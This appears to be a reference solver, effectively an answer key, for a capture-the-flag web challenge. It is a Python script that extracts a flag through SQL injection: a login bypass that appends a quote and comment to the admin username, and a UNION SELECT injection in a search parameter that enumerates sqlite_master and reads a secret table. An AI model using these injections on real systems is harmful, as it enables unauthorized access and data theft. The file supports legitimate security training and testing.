"""Reference solver. Does the intended steps only; knows its own template."""
import re, requests

def solve(base: str, params: dict) -> str:
    s = requests.Session()
    if params["style"] == "login_bypass":
        r = s.post(base + "/login", data={"username": params["admin_user"] + "'--", "password": "x"}, allow_redirects=True)
        return re.search(r"CTF\{[0-9a-f]+\}", r.text).group(0)
    # union_search: find table name, then read it
    def union(col, rest):
        return s.get(base + "/search", params={"q": "zzz' UNION SELECT " + col + ",'x' " + rest + " --"}).text
    t = re.search(r"(secret_[a-z]+)", union("name", "FROM sqlite_master WHERE type='table'")).group(1)
    return re.search(r"CTF\{[0-9a-f]+\}", union("value", "FROM " + t)).group(0)
